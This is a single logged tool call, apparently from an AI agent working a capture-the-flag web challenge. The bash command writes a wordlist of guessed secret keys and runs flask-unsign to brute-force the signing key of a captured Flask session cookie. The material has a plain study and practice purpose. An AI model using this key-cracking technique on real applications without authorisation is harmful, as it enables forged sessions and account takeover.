# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cat \u003e /tmp/wl.txt \u003c\u003c'EOF'\nsecret\nsecret_key\nsupersecret\nflag\ntrading\ntrading-platform\ntradingplatform\nchangeme\ns3cr3t\nsecretkey\nyou-will-never-guess\nkeyboard cat\nthis-is-a-secret-key\nmy-secret-key\ntest\ndev\nflask\npassword\nadmin\n123456\nctf\nsecret123\npassword123\nadmin123\nroot\ntoor\nqwerty\nletmein\nabc123\n1234567890\nsuperman\nsession\napp\nkey\ndefault\nexample\ndemo\nsample\njwt_secret\nSECRET_KEY\nsupersecretkey\nverysecret\nhardtoguess\ntrading_app_secret\ntradingsecret\nEOF\nflask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw0ZVg.OctH5hbJs3g-yrk0Ny-uwFZ8pXQ' --wordlist /tmp/wl.txt 2\u003e\u00261 | tail -3","timeout":120},"identifier":"flask_unsign_file_wl"}
```

